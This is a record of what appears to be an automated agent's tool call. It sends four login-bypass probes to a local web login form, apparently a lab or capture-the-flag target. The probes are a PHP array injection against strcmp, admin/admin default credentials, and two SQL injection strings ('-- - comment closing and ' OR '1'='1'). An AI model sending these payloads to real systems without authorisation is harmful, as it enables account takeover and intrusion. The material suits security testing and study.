# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"password_array","params":{"body":"username=admin\u0026password[]=x","content-type":"application/x-www-form-urlencoded","max-body-size":1200,"method":"POST","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"password 数组注入测试 strcmp/字符串函数类型绕过","tool_name":"do_http_request"},{"identifier":"admin_admin","params":{"form":{"password":"admin","username":"admin"},"max-body-size":1200,"method":"POST","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"admin/admin 默认口令基线","tool_name":"do_http_request"},{"identifier":"sqli_password","params":{"form":{"password":"admin'-- -","username":"admin"},"max-body-size":1200,"method":"POST","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"password 字段 SQL 注入注释闭合","tool_name":"do_http_request"},{"identifier":"sqli_union","params":{"form":{"password":"' OR '1'='1","username":"admin"},"max-body-size":1200,"method":"POST","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"password 字段 OR 恒真测试","tool_name":"do_http_request"}],"identifier":"login_probe_round2"}
```

